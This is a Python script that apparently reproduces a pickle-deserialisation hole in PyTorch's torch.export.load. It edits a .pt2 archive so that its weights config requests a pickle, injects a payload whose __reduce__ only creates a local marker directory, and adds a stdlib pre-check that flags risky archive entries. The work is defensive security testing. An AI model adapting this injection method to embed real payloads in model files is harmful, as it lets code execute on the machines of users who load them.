# Harmless reproduction: does torch.export.load run a pickle that an edited .pt2 archive asks for? Payload only creates a marker directory in this folder.
import torch, zipfile, json, os, pickle, sys
class M(torch.nn.Module):
    def __init__(s): super().__init__(); s.w=torch.nn.Parameter(torch.ones(1))
    def forward(s,x): return x+s.w
mk=os.path.join(os.getcwd(),"marker_dir")
if os.path.isdir(mk): os.rmdir(mk)
torch.export.save(torch.export.export(M(),(torch.ones(1),)),"b.pt2")
class P:
    def __reduce__(s): return (os.mkdir,(mk,))
pay=pickle.dumps(P()); R={"torch":torch.__version__}
def build(src,dst):
    with zipfile.ZipFile(src) as a, zipfile.ZipFile(dst,"w") as b:
        root=a.namelist()[0].split("/")[0]
        for it in a.infolist():
            c=a.read(it.filename)
            if it.filename.endswith("model_weights_config.json"):
                j=json.loads(c); j["config"]["extra"]={"path_name":"extra","is_param":False,"use_pickle":True,"tensor_meta":None}; c=json.dumps(j).encode(); R["edited"]="weights config"
            if it.filename.endswith("data/weights/model.pt"): c=pay; R["edited"]="weights/model.pt"
            b.writestr(it,c)
        if R.get("edited")=="weights config": b.writestr(zipfile.ZipInfo(f"{root}/data/weights/extra"),pay)
build("b.pt2","m.pt2")
try: torch.export.load("m.pt2"); R["load"]="returned"
except Exception as e: R["load"]=f"raised {type(e).__name__}: {str(e)[:120]}"
R["code_ran_during_load"]=os.path.isdir(mk)
if os.path.isdir(mk): os.rmdir(mk)
# stdlib-only pre-check that an importer can run without importing torch
def precheck(p):
    bad=[]
    with zipfile.ZipFile(p) as z:
        for n in z.namelist():
            if n.endswith((".pt",".pkl",".so",".dll",".pyd",".cubin")) or "/aotinductor/" in n or "custom_obj" in n or "opaque" in n: bad.append(n)
            if n.endswith("_config.json"):
                for k,v in json.loads(z.read(n)).get("config",{}).items():
                    if v.get("use_pickle"): bad.append(n+":"+k)
    return bad
R["precheck_benign"]=precheck("b.pt2"); R["precheck_edited"]=precheck("m.pt2")
for f in ("b.pt2","m.pt2"): os.remove(f)
print(json.dumps(R,indent=1))
